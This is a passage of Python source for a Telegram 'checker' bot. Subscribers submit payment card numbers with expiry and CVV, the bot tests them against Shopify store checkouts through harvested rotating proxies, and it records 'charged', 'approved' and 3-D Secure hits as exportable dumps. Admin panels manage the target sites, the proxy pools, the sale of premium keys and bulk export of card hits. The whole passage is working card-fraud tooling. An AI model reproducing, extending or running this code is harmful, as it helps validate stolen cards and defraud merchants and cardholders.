        _start_check(uid, m.from_user.username or str(uid), m.chat.id, w.message_id, "custom")
    except Exception as e: log.warning(f"fsm_custom_proxy: {e}")

# ── FSM: user saved proxy paste (from /proxy panel) ────────────
@bot.message_handler(content_types=["text"],
                     func=lambda m: _user_state.get(m.from_user.id, {}).get("awaiting_saved_proxy"))
def fsm_user_saved_proxy(m):
    try:
        uid = m.from_user.id
        st = _user_state.get(uid, {})
        if not st.get("awaiting_saved_proxy"): return
        raw = (m.text or "").strip()
        pxy = normalise_proxy(raw)
        w = bot.reply_to(m, "⏳ Tᴇsᴛɪɴɢ…")
        lat = _test_proxy_sync(pxy)
        if lat is None:
            bot.edit_message_text(panel("❌ Fᴀɪʟᴇᴅ", "Pʀᴏxʏ ᴅᴏᴇs ɴᴏᴛ ʀᴇsᴘᴏɴᴅ"),
                m.chat.id, w.message_id, reply_markup=kb_proxy_panel(uid)); return
        mm = re.match(r"^([a-z]+)://([\d.]+):(\d+)$", pxy)
        if not mm:
            bot.edit_message_text(panel("❌", "Cannot parse"),
                m.chat.id, w.message_id); return
        t, ip, port = mm.group(1), mm.group(2), int(mm.group(3))
        db_set_user_proxy(uid, ip, port, t)
        st["awaiting_saved_proxy"] = False
        bot.edit_message_text(panel("✅⚘ Sᴀᴠᴇᴅ",
            f"◈ Hᴏsᴛ ▸ <code>{ip}:{port}</code>\n◈ Lᴀᴛᴇɴᴄʏ ▸ {lat}ms"),
            m.chat.id, w.message_id, reply_markup=kb_proxy_panel(uid))
    except Exception as e: log.warning(f"fsm_saved_proxy: {e}")

# ── FSM: broadcast capture ─────────────────────────────────────
@bot.message_handler(
    content_types=["text","photo","video","animation","document",
                   "voice","video_note","audio","sticker"],
    func=lambda m: m.from_user.id in ADMIN_IDS
                   and _admin_state.get(m.from_user.id, {}).get("action") == "broadcast_capture")
def fsm_broadcast_capture(m):
    uid = m.from_user.id
    st = _admin_state[uid]
    mtype = _detect_msg_type(m)
    if m.media_group_id:
        bot.reply_to(m, panel("⚠️ Aʟʙᴜᴍs Nᴏᴛ Sᴜᴘᴘᴏʀᴛᴇᴅ",
            "Sᴇɴᴅ sɪɴɢʟᴇ ᴍᴇᴅɪᴀ.")); return
    if mtype == "unknown":
        bot.reply_to(m, panel("❌ Uɴsᴜᴘᴘᴏʀᴛᴇᴅ Tʏᴘᴇ")); return
    text = m.text or m.caption or ""
    uids = db_all_uids()
    st.update({"action": "broadcast_confirm", "src_chat_id": m.chat.id,
               "src_msg_id": m.message_id, "src_type": mtype, "src_text": text})
    _admin_state[uid] = st
    preview = f"◈ Tʏᴘᴇ ▸ {TYPE_ICON.get(mtype,'')} {mtype.upper()}\n◈ Tᴀʀɢᴇᴛs ▸ {len(uids)} ᴜsᴇʀs\n"
    if text:
        preview += f"{D2}\n◈ Pʀᴇᴠɪᴇᴡ ▸\n{text[:300]}"
        if len(text) > 300: preview += "…"
    bot.reply_to(m, panel("📢 Bʀᴏᴀᴅᴄᴀsᴛ Pʀᴇᴠɪᴇᴡ", preview),
        reply_markup=types.InlineKeyboardMarkup([
            [Btn("✅⚘ Sᴇɴᴅ ᴛᴏ Aʟʟ", style="success", callback_data="bc_send"),
             Btn("❌ Cᴀɴᴄᴇʟ", style="danger", callback_data="bc_cancel")],
        ]))

# ── FSM: admin captures (site/pxy/api/key/user) ────────────────
@bot.message_handler(content_types=["text","document"],
                     func=lambda m: m.from_user.id in ADMIN_IDS
                                    and _admin_state.get(m.from_user.id, {}).get("action")
                                    in ("site_add","pxy_add","api_add","key_gen_qty",
                                        "user_ban","user_premium"))
def fsm_admin_capture(m):
    try:
        uid = m.from_user.id
        st = _admin_state.get(uid, {})
        action = st.get("action")
        cid, mid = m.chat.id, st.get("msg_id")

        def edit(t, mk=None):
            try: bot.edit_message_text(t, cid, mid, reply_markup=mk, parse_mode="HTML")
            except Exception: bot.send_message(cid, t, reply_markup=mk, parse_mode="HTML")

        text = m.text or ""
        if m.document:
            try:
                fi = bot.get_file(m.document.file_id)
                text = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
            except Exception:
                edit(panel("❌", "Could not read file"), kb_cancel()); return

        if action == "site_add":
            added = 0
            for line in text.splitlines():
                u = line.strip().rstrip("/")
                if not u: continue
                if not u.startswith("http"): u = "https://" + u
                if _append_line(F_SITES, u): added += 1
            _refresh_site(); _admin_state.pop(uid, None)
            edit(panel("✅⚘ Sɪᴛᴇꜱ Aᴅᴅᴇᴅ",
                f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ ▸ {len(_read_lines(F_SITES))}"),
                types.InlineKeyboardMarkup([
                    [Btn("🔗 Sɪᴛᴇꜱ", callback_data="adm_sites")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]])); return

        if action == "pxy_add":
            w = m.reply_to_message if m.reply_to_message else None
            added = 0
            tested = 0
            for line in text.splitlines():
                raw = line.strip()
                if not raw: continue
                pxy = normalise_proxy(raw)
                mm = re.match(r"^([a-z]+)://(?:[^@]*@)?([\d.]+):(\d+)$", pxy)
                if not mm: continue
                t, ip, port = mm.group(1), mm.group(2), int(mm.group(3))
                tested += 1
                lat = _test_proxy_sync(pxy, timeout=6)
                if lat is None: continue
                db_add_proxy(ip, port, t, lat, 'manual', added_by=uid)
                added += 1
            _admin_state.pop(uid, None)
            edit(panel("✅⚘ Pʀᴏxɪᴇꜱ Aᴅᴅᴇᴅ",
                f"◈ Tᴇsᴛᴇᴅ ▸ {tested}\n◈ Lɪᴠᴇ ▸ {added}\n"
                f"◈ Tᴏᴛᴀʟ Pᴏᴏʟ ▸ {db_live_proxy_count()}"),
                types.InlineKeyboardMarkup([
                    [Btn("🌐 Pʀᴏxɪᴇꜱ", callback_data="adm_pxys")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]])); return

        if action == "api_add":
            added = 0
            for line in text.splitlines():
                u = line.strip()
                if not u: continue
                if not u.startswith("http"): u = "https://" + u
                if _append_line(F_APIS, u):
                    _api_alive[u] = True; _api_fails[u] = 0; _api_parked_at[u] = 0
                    added += 1
            _refresh_api(); _admin_state.pop(uid, None)
            edit(panel("✅⚘ Aᴘɪꜱ Aᴅᴅᴇᴅ",
                f"◈ Aᴅᴅᴇᴅ ▸ {added}\n◈ Tᴏᴛᴀʟ ▸ {len(_read_lines(F_APIS))}"),
                types.InlineKeyboardMarkup([
                    [Btn("📡 Aᴘɪꜱ", callback_data="adm_apis")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]])); return

        if action == "key_gen_qty":
            try: qty = max(1, min(100, int(text.strip())))
            except ValueError:
                edit(panel("❌", "Enter number 1-100"), kb_cancel("adm_keys")); return
            plan = st.get("plan", "premium"); days = st.get("days", 30); mx = st.get("max_users", 1)
            keys = []
            for _ in range(qty):
                slug = "MULTI" if mx > 1 else "SOLO"
                k = f"{slug}-{''.join(random.choices(string.ascii_uppercase+string.digits, 6))}-{days}D-{mx}U"
                db_save_key(k, plan, days, mx, uid); keys.append(k)
            _admin_state.pop(uid, None)
            body = "\n".join(f"<code>{k}</code>" for k in keys[:20])
            if len(keys) > 20: body += f"\n... +{len(keys)-20} more"
            edit(panel(f"✅⚘ {len(keys)} Kᴇʏꜱ Gᴇɴᴇʀᴀᴛᴇᴅ",
                f"◈ Pʟᴀɴ ▸ {plan}\n◈ Dᴀʏꜱ ▸ {days}\n◈ Mᴀx ▸ {mx}\n{D2}\n{body}"),
                types.InlineKeyboardMarkup([
                    [Btn("🔑 Kᴇʏꜱ", callback_data="adm_keys")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]])); return

        if action == "user_ban":
            try: target = int(text.strip())
            except ValueError:
                edit(panel("❌", "Enter UID"), kb_cancel("adm_users")); return
            if not db_get_user(target):
                edit(panel("❌ Nᴏᴛ Fᴏᴜɴᴅ", f"UID {target}"), kb_cancel("adm_users")); return
            with _dbl, dbc() as c:
                c.execute("UPDATE users SET plan='banned',expires=0 WHERE uid=?", (target,))
            _admin_state.pop(uid, None)
            edit(panel("🔨 Bᴀɴɴᴇᴅ", f"UID <code>{target}</code>"),
                types.InlineKeyboardMarkup([
                    [Btn("👥 Uꜱᴇʀꜱ", callback_data="adm_users")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]])); return

        if action == "user_premium":
            try:
                parts = text.strip().split()
                target = int(parts[0]); days = int(parts[1]) if len(parts) > 1 else 30
            except (ValueError, IndexError):
                edit(panel("❌", "Format: <uid> <days>"), kb_cancel("adm_users")); return
            if not db_get_user(target): db_upsert_user(target, "")
            db_set_plan(target, "premium", days)
            _admin_state.pop(uid, None)
            edit(panel("✅⚘ Pʀᴇᴍɪᴜᴍ Gʀᴀɴᴛᴇᴅ",
                f"◈ UID ▸ {target}\n◈ Dᴀʏꜱ ▸ {days}"),
                types.InlineKeyboardMarkup([
                    [Btn("👥 Uꜱᴇʀꜱ", callback_data="adm_users")],
                    [Btn("🏠 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")]])); return
    except Exception as e:
        log.warning(f"fsm_admin: {e}")

# ── worker start helper ────────────────────────────────────────
def _start_check(uid, uname, cid, mid, proxy_mode):
    st = _user_state.get(uid, {})
    cards = st.get("cards", [])
    site = st.get("site", "")
    custom = st.get("custom_proxy", "") if proxy_mode == "custom" else ""
    if not cards: return
    if _bulk_active.get(uid): return

    pxy_label = {"auto":"🤖 Bot Auto","user":"🥷 My Proxy",
                 "custom":"✏️ Custom","none":"🚫 None"}.get(proxy_mode, proxy_mode)
    try:
        bot.edit_message_text(
            panel("⏳ Sᴛᴀʀᴛɪɴɢ…",
                f"Cᴀʀᴅꜱ {len(cards)}\nPʀᴏxʏ {pxy_label}"),
            cid, mid, reply_markup=kb_stop(uid), parse_mode="HTML")
    except Exception: pass

    threading.Thread(
        target=_run_worker_thread,
        args=(cid, mid, uid, uname, cards, site, proxy_mode, custom, pxy_label),
        daemon=True, name=f"worker-{uid}"
    ).start()

# ── callbacks ──────────────────────────────────────────────────
@bot.callback_query_handler(func=lambda c: True)
def handle_cb(call):
    try:
        uid = call.from_user.id
        uname = call.from_user.username or str(uid)
        data = call.data
        cid, mid = call.message.chat.id, call.message.message_id
        db_upsert_user(uid, uname)

        def edit(t, mk=None):
            try: bot.edit_message_text(t, cid, mid, reply_markup=mk, parse_mode="HTML")
            except Exception: pass
        def ans(t="", alert=False):
            try: bot.answer_callback_query(call.id, t, show_alert=alert)
            except Exception: pass

        if data == "noop": ans(); return

        # ── stop ───────────────────────────────────────────────
        if data.startswith("stop_"):
            target = int(data.split("_")[1])
            if uid != target and uid not in ADMIN_IDS: ans("🚫", True); return
            ev = _bulk_stop.get(target)
            if ev and _bulk_active.get(target): ev.set(); ans("⛔ Sᴛᴏᴘᴘɪɴɢ…")
            else: ans("Nᴏ ᴀᴄᴛɪᴠᴇ", True)
            return

        # ── user menu ──────────────────────────────────────────
        if data == "menu_main":
            _admin_state.pop(uid, None)
            edit(panel(f"⚡ {BOT_NAME}",
                f"◈ Uꜱᴇʀ ▸ @{uname}\n◈ Pʟᴀɴ ▸ {db_plan_label(uid)}\n"
                f"◈ Pʀᴏxɪᴇꜱ ▸ {db_live_proxy_count()} ʟɪᴠᴇ",
                "Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ"), kb_main(uid))

        elif data == "menu_checker":
            if not db_is_premium(uid): ans("🔒 Pʀᴇᴍɪᴜᴍ", True); return
            edit(panel("🔍 Cʜᴇᴄᴋᴇʀ", "/chk cc|mm|yy|cvv\n/chk (reply .txt)"), kb_checker())

        elif data == "menu_buy":
            edit(panel("💎 Pʟᴀɴꜱ", f"$7 → 7ᴅ\n$15 → 1M\n$35 → 3M\n\nCᴏɴᴛᴀᴄᴛ {OWNER_TG}",
                f"🤖 {BOT_NAME}"),
                types.InlineKeyboardMarkup([
                    [Btn("💎 Bᴜʏ", style="success", url=f"https://t.me/{OWNER_TG.lstrip('@')}")],
                    [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_main")],
                ]))

        elif data == "menu_proxy":
            p = db_get_user_proxy(uid)
            body = (f"◈ Hᴏsᴛ ▸ <code>{p['ip']}:{p['port']}</code>\n◈ Tʏᴘᴇ ▸ {p['type']}"
                    if p else "◈ Nᴏ ᴘʀᴏxʏ sᴇᴛ\n◈ Tᴀᴘ ➕ ᴛᴏ ᴀᴅᴅ")
            edit(panel("🌐 Mʏ Pʀᴏxʏ", body), kb_proxy_panel(uid))

        elif data == "menu_mydump":
            dumps = db_user_dumps(uid, limit=50)
            if not dumps:
                edit(panel("📥 Mʏ Dᴜᴍᴘ", "Nᴏ ʜɪᴛs ʏᴇᴛ"), kb_back()); return
            L = []
            for d in dumps[:30]:
                icon = {"charged":"💎","approved":"✅⚘","threeds":"🤦‍♂️"}.get(d["kind"], "•")
                L.append(f"{icon} <code>{d['card']}</code> ▸ {d['response']}")
            edit(panel(f"📥 Mʏ Dᴜᴍᴘ ({len(dumps)})", "\n".join(L)), kb_back())

        elif data == "menu_tools":
            edit(panel("🛠️ Tᴏᴏʟꜱ",
                "/bin — Bɪɴ Lᴏᴏᴋᴜᴘ\n/proxy — Mʏ Pʀᴏxʏ\n"
                "/mydump — Mʏ Dᴜᴍᴘ\n/stats — Sᴛᴀᴛꜱ"), kb_back())

        elif data == "menu_stats":
            tu, tp, tk = db_stats()
            ps = db_proxy_stats()
            a = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
            body = (f"Uꜱᴇʀꜱ {tu} (💎{tp})\nSɪᴛᴇꜱ {len(_read_lines(F_SITES))}\n"
                    f"Pʀᴏxɪᴇꜱ {ps['live']} ʟɪᴠᴇ\n"
                    f"Aᴘɪꜱ {a}/{len(_read_lines(F_APIS))}\nKᴇʏꜱ {tk}")
            edit(panel("📊 Sᴛᴀᴛꜱ", body), kb_back())

        # ── user proxy panel ───────────────────────────────────
        elif data == "up_set":
            _user_state.setdefault(uid, {})["awaiting_saved_proxy"] = True
            edit(panel("➕ Sᴇᴛ Pʀᴏxʏ",
                "Sᴇɴᴅ ɪɴ ᴛʜɪs ᴄʜᴀᴛ:\n<code>ip:port</code>\n"
                "ᴏʀ <code>user:pass@ip:port</code>\nᴏʀ <code>socks5://ip:port</code>"),
                kb_back("menu_proxy"))

        elif data == "up_test":
            p = db_get_user_proxy(uid)
            if not p: ans("Nᴏ ᴘʀᴏxʏ sᴇᴛ", True); return
            ans("⏳ Tᴇsᴛɪɴɢ…")
            pxy = db_pick_user_proxy(uid)
            lat = _test_proxy_sync(pxy)
            if lat is None:
                edit(panel("❌ Dᴇᴀᴅ", f"<code>{p['ip']}:{p['port']}</code>"), kb_proxy_panel(uid))
            else:
                edit(panel("✅⚘ Lɪᴠᴇ", f"◈ Hᴏsᴛ ▸ <code>{p['ip']}:{p['port']}</code>\n"
                                     f"◈ Lᴀᴛᴇɴᴄʏ ▸ {lat}ms"), kb_proxy_panel(uid))

        elif data == "up_remove":
            db_remove_user_proxy(uid)
            ans("✅⚘ Removed")
            edit(panel("🌐 Mʏ Pʀᴏxʏ", "◈ Nᴏ ᴘʀᴏxʏ sᴇᴛ"), kb_proxy_panel(uid))

        # ── checker flow ───────────────────────────────────────
        elif data == "gate_shopify":
            if not db_is_premium(uid): ans("🔒", True); return
            if not _user_state.get(uid, {}).get("cards"): ans("Nᴏ ᴄᴀʀᴅꜱ", True); return
            edit(panel("🛒 Sɪᴛᴇ", "Cʜᴏᴏsᴇ:"), kb_site())

        elif data == "site_bot":
            site = _next_site()
            if not site: ans("Nᴏ ꜱɪᴛᴇꜱ", True); return
            _user_state.setdefault(uid, {})["site"] = site
            edit(panel("🌐 Pʀᴏxʏ", f"Sɪᴛᴇ: {site.replace('https://','')}\nCʜᴏᴏsᴇ ᴘʀᴏxʏ:"),
                 kb_proxy_picker(uid))

        elif data == "site_custom":
            _user_state.setdefault(uid, {})["awaiting_site"] = True
            edit(panel("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ", "Sᴇɴᴅ ᴜʀʟ:"))

        elif data == "site_mode_back":
            edit(panel("🔍 Cʜᴇᴄᴋᴇʀ", "Cʜᴏᴏsᴇ:"), kb_checker())

        elif data == "pxy_auto":
            _start_check(uid, uname, cid, mid, "auto"); ans()

        elif data == "pxy_user":
            p = db_get_user_proxy(uid)
            if not p: ans("Nᴏ sᴀᴠᴇᴅ ᴘʀᴏxʏ", True); return
            _start_check(uid, uname, cid, mid, "user"); ans()

        elif data == "pxy_set_user":
            _user_state.setdefault(uid, {})["awaiting_saved_proxy"] = True
            edit(panel("🥷 Sᴇᴛ Mʏ Pʀᴏxʏ",
                "Sᴇɴᴅ ɪɴ ᴛʜɪs ᴄʜᴀᴛ:\n<code>ip:port</code>"),
                kb_cancel("menu_proxy"))

        elif data == "pxy_custom":
            _user_state.setdefault(uid, {})["awaiting_custom_proxy"] = True
            edit(panel("✏️ Cᴜꜱᴛᴏᴍ Pʀᴏxʏ",
                "Sᴇɴᴅ ᴘʀᴏxʏ ꜰᴏʀ ᴛʜɪs ᴄʜᴇᴄᴋ ᴏɴʟʏ:\n"
                "<code>ip:port</code> / <code>socks5://ip:port</code>"),
                types.InlineKeyboardMarkup([
                    [Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_none")],
                ]))

        elif data == "pxy_none":
            _start_check(uid, uname, cid, mid, "none"); ans()

        # ── admin panel ────────────────────────────────────────
        elif data == "adm_panel":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state.pop(uid, None)
            tu, tp, tk = db_stats()
            ps = db_proxy_stats()
            body = (f"◈ Uꜱᴇʀꜱ ▸ {tu} (💎{tp})\n"
                    f"◈ Sɪᴛᴇꜱ ▸ {len(_read_lines(F_SITES))}\n"
                    f"◈ Pʀᴏxɪᴇꜱ ▸ {ps['live']} ʟɪᴠᴇ ({ps['auto']}🤖 · {ps['manual']}🥷)\n"
                    f"◈ Aᴘɪꜱ ▸ {sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))}/{len(_read_lines(F_APIS))}\n"
                    f"◈ Kᴇʏꜱ ▸ {tk}")
            edit(panel("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", body, "Mᴀɴᴀɢᴇ ᴇᴠᴇʀʏᴛʜɪɴɢ ᴠɪᴀ ʙᴜᴛᴛᴏɴs"), kb_admin())

        # ── admin proxies ──────────────────────────────────────
        elif data == "adm_pxys":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            ps = db_proxy_stats()
            hs = _harvest_state
            body = (f"◈ Lɪᴠᴇ ▸ {ps['live']}\n"
                    f"◈ Aᴜᴛᴏ ▸ {ps['auto']}\n"
                    f"◈ Mᴀɴᴜᴀʟ ▸ {ps['manual']}\n"
                    f"◈ Aᴠɢ Lᴀᴛ ▸ {ps['avg']}ms\n"
                    f"◈ Usᴇʀ Pʀᴏᴠɪᴅᴇʀs ▸ {ps['user_providers']}\n{D2}\n"
                    f"◈ Hᴀʀᴠᴇsᴛ Cʏᴄʟᴇ ▸ {hs['cycle']}\n"
                    f"◈ Lᴀsᴛ ▸ {hs['last_msg'] or 'idle'}\n"
                    f"◈ Rᴜɴɴɪɴɢ ▸ {'✅⚘' if hs['running'] else '⏸'}")
            edit(panel("🌐 Pʀᴏxɪᴇꜱ Mᴀɴᴀɢᴇʀ", body), kb_adm_proxies())

        elif data == "adm_pxys_add":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _admin_state[uid] = {"action": "pxy_add", "msg_id": mid}
            edit(panel("➕ Aᴅᴅ Pʀᴏxɪᴇꜱ",
                "Sᴇɴᴅ ᴏɴᴇ ᴘᴇʀ ʟɪɴᴇ. Eᴀᴄʜ ɢᴇᴛs ᴛᴇsᴛᴇᴅ.\n"
                "<code>1.2.3.4:8080\nsocks5://5.6.7.8:1080</code>"),
                kb_cancel("adm_pxys"))

        elif data == "adm_pxys_view":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            items = _pxys_list()
            page = _admin_page.get(f"{uid}_pxys", 0)
            if not items:
                edit(panel("🌐 Pʀᴏxɪᴇꜱ", "Lɪsᴛ ɪs ᴇᴍᴘᴛʏ"), kb_adm_proxies()); return
            edit(panel(f"🌐 Lɪᴠᴇ Pʀᴏxɪᴇꜱ ({len(items)})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("pxys", items, page, "pxy"))

        elif data.startswith("pxy_pg_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            page = int(data.split("_")[2]); _admin_page[f"{uid}_pxys"] = page
            edit(panel(f"🌐 Lɪᴠᴇ Pʀᴏxɪᴇꜱ ({len(_pxys_list())})", "Tᴀᴘ ❌ ᴛᴏ ᴅᴇʟᴇᴛᴇ"),
                 kb_adm_list("pxys", _pxys_list(), page, "pxy"))

        elif data.startswith("pxy_del_"):
            if uid not in ADMIN_IDS: ans("🚫", True); return
            idx = int(data.split("_")[2])
            ok, val = _delete_item("pxys", idx)
            ans("✅⚘ Removed" if ok else f"❌ {val}")
            edit(panel(f"🌐 Lɪᴠᴇ Pʀᴏxɪᴇꜱ ({len(_pxys_list())})",
                f"◈ Rᴇᴍᴏᴠᴇᴅ ▸ {val}" if ok else f"❌ {val}"),
                kb_adm_list("pxys", _pxys_list(), _admin_page.get(f"{uid}_pxys", 0), "pxy"))

        elif data == "pxy_harvest":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            if _harvest_state["running"]:
                ans("Hᴀʀᴠᴇsᴛ ɪɴ ᴘʀᴏɢʀᴇss", True); return
            ans("🌾 Hᴀʀᴠᴇsᴛ sᴛᴀʀᴛᴇᴅ")
            threading.Thread(target=lambda: asyncio.run(_harvest_once()),
                             daemon=True, name="harvest-manual").start()
            edit(panel("🌾 Hᴀʀᴠᴇsᴛ Rᴜɴɴɪɴɢ",
                "Sᴄʀᴀᴘɪɴɢ ᴀɴᴅ ᴛᴇsᴛɪɴɢ ᴘʀᴏxɪᴇs…\n"
                "Rᴇsᴜʟᴛs sᴀᴠᴇᴅ ᴛᴏ ᴘᴏᴏʟ."),
                kb_adm_proxies())

        elif data == "pxy_export":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            with dbc() as c:
                rows = c.execute("SELECT ip,port,type,latency FROM proxies "
                                 "WHERE latency>0 ORDER BY latency").fetchall()
            if not rows:
                ans("Pᴏᴏʟ ᴇᴍᴘᴛʏ", True); return
            L = [f"{r['type']}://{r['ip']}:{r['port']}" for r in rows]
            try:
                bot.send_document(cid, io.BytesIO("\n".join(L).encode()),
                    visible_file_name=f"proxies_{int(time.time())}.txt",
                    caption=panel("📥 Pʀᴏxʏ Exᴘᴏʀᴛ",
                        f"◈ Tᴏᴛᴀʟ ▸ {len(rows)}\n◈ Aᴠɢ Lᴀᴛ ▸ {db_proxy_stats()['avg']}ms"),
                    parse_mode="HTML")
                ans("✅⚘ Exᴘᴏʀᴛᴇᴅ")
            except Exception as e:
                ans(f"❌ {e}", True)

        elif data == "pxy_clear_auto":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("⚠️ Cʟᴇᴀʀ Aᴜᴛᴏ?",
                "Rᴇᴍᴏᴠᴇs ᴀʟʟ ʜᴀʀᴠᴇsᴛᴇᴅ ᴘʀᴏxɪᴇs.\nMᴀɴᴜᴀʟ ᴏɴᴇs sᴛᴀʏ."),
                kb_confirm("clear_auto_pxy", "adm_pxys"))

        elif data == "conf_clear_auto_pxy":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            db_clear_proxies("WHERE source='auto'")
            ans("✅⚘ Auto ᴄʟᴇᴀʀᴇᴅ")
            edit(panel("🌐 Pʀᴏxɪᴇꜱ", f"◈ Lɪᴠᴇ ▸ {db_live_proxy_count()}"), kb_adm_proxies())

        elif data == "pxy_clear_all":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("⚠️ Cʟᴇᴀʀ ALL?",
                "Rᴇᴍᴏᴠᴇs ᴇᴠᴇʀʏ ᴘʀᴏxʏ (ᴀᴜᴛᴏ + ᴍᴀɴᴜᴀʟ).\nIʀʀᴇᴠᴇʀsɪʙʟᴇ."),
                kb_confirm("clear_all_pxy", "adm_pxys"))

        elif data == "conf_clear_all_pxy":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            db_clear_proxies()
            ans("✅⚘ All ᴄʟᴇᴀʀᴇᴅ")
            edit(panel("🌐 Pʀᴏxɪᴇꜱ", "◈ Lɪᴠᴇ ▸ 0"), kb_adm_proxies())

        # ── admin dumps ────────────────────────────────────────
        elif data == "adm_dumps":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            dumps = db_all_dumps(limit=50)
            L = []
            for d in dumps[:30]:
                icon = {"charged":"💎","approved":"✅⚘","threeds":"🤦‍♂️"}.get(d["kind"], "•")
                L.append(f"{icon} <code>{d['card']}</code> ▸ @{d['username']}")
            body = "\n".join(L) if L else "Nᴏ ʜɪᴛs ʏᴇᴛ"
            edit(panel(f"📥 Rᴇᴄᴇɴᴛ Dᴜᴍᴘꜱ ({len(dumps)})", body),
                types.InlineKeyboardMarkup([
                    [Btn("📥 Exᴘᴏʀᴛ ALL (.ᴛxᴛ)", callback_data="dump_export")],
                    [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
                ]))

        elif data == "dump_export":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            dumps = db_all_dumps(limit=10000)
            if not dumps:
                ans("Nᴏ ᴅᴜᴍᴘꜱ", True); return
            L = []
            for d in dumps:
                tag = d["kind"].upper()
                L.append(f"{d['card']} | {d['site']} | {d['price']} | {d['response']} | @{d['username']} | {tag}")
            try:
                bot.send_document(cid, io.BytesIO("\n".join(L).encode()),
                    visible_file_name=f"dumps_{int(time.time())}.txt",
                    caption=panel("📥 Dᴜᴍᴘꜱ Exᴘᴏʀᴛ", f"◈ Tᴏᴛᴀʟ ▸ {len(dumps)}"),
                    parse_mode="HTML")
                ans("✅⚘ Exᴘᴏʀᴛᴇᴅ")
            except Exception as e:
                ans(f"❌ {e}", True)

        # ── harvest admin panel ────────────────────────────────
        elif data == "adm_harvest":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            hs = _harvest_state
            body = (f"◈ Eɴᴀʙʟᴇᴅ ▸ {'✅⚘' if hs['enabled'] else '❌'}\n"
                    f"◈ Rᴜɴɴɪɴɢ ▸ {'✅⚘' if hs['running'] else '⏸'}\n"
                    f"◈ Cʏᴄʟᴇ ▸ {hs['cycle']}\n"
                    f"◈ Lᴀsᴛ Sᴄʀᴀᴘᴇ ▸ {hs['scraped']}\n"
                    f"◈ Lᴀsᴛ Tᴇsᴛᴇᴅ ▸ {hs['tested']}\n"
                    f"◈ Lᴀsᴛ Aʟɪᴠᴇ ▸ {hs['alive']}\n"
                    f"◈ Iɴᴛᴇʀᴠᴀʟ ▸ {HARVEST_INTERVAL}s\n{D2}\n"
                    f"◈ Pᴏᴏʟ ▸ {db_live_proxy_count()} ʟɪᴠᴇ\n"
                    f"◈ {hs['last_msg'] or 'idle'}")
            kb = types.InlineKeyboardMarkup([
                [Btn("🌾 Hᴀʀᴠᴇsᴛ Nᴏᴡ", style="success", callback_data="pxy_harvest")],
                [Btn("⏸ Tᴏɢɢʟᴇ Aᴜᴛᴏ", callback_data="harvest_toggle")],
                [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
            ])
            edit(panel("🌾 Hᴀʀᴠᴇsᴛ Sᴛᴀᴛᴜs", body), kb)

        elif data == "harvest_toggle":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            _harvest_state["enabled"] = not _harvest_state["enabled"]
            ans(f"{'✅⚘ Enabled' if _harvest_state['enabled'] else '⏸ Disabled'}")
            handle_cb(type('obj', (object,), {
                'from_user': call.from_user, 'data': 'adm_harvest',
                'message': call.message, 'id': call.id})())

        # ── stats ──────────────────────────────────────────────
        elif data == "adm_stats":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            tu, tp, tk = db_stats()
            ps = db_proxy_stats()
            a_alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
            body = (f"◈ Uꜱᴇʀꜱ ▸ {tu}\n◈ Pʀᴇᴍɪᴜᴍ ▸ {tp}\n"
                    f"◈ Sɪᴛᴇꜱ ▸ {len(_read_lines(F_SITES))}\n"
                    f"◈ Pʀᴏxɪᴇꜱ ▸ {ps['live']} ʟɪᴠᴇ\n"
                    f"◈ Aᴘɪꜱ ▸ {a_alive}/{len(_read_lines(F_APIS))}\n"
                    f"◈ Kᴇʏꜱ ▸ {tk}\n{D2}\n⏱ {ist_now()}")
            edit(panel("📊 Bᴏᴛ Sᴛᴀᴛꜱ", body), kb_back("adm_panel"))

        elif data == "adm_cleanup":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("🧹 Cʟᴇᴀɴᴜᴘ",
                "Dᴇʟᴇᴛᴇ ʙʏ ᴄᴀᴛᴇɢᴏʀʏ"),
                types.InlineKeyboardMarkup([
                    [Btn("🗑 Pᴀʀᴋᴇᴅ Aᴘɪꜱ", style="danger", callback_data="clean_apis")],
                    [Btn("🗑 Uɴᴜsᴇᴅ Kᴇʏs", style="danger", callback_data="clean_keys_unused")],
                    [Btn("🗑 Exᴘɪʀᴇᴅ Kᴇʏs", style="danger", callback_data="clean_keys_expired")],
                    [Btn("🗑 Dᴇᴀᴅ Pʀᴏxɪᴇs", style="danger", callback_data="clean_pxys")],
                    [Btn("🔙 Aᴅᴍɪɴ", style="danger", callback_data="adm_panel")],
                ]))

        elif data == "clean_apis":
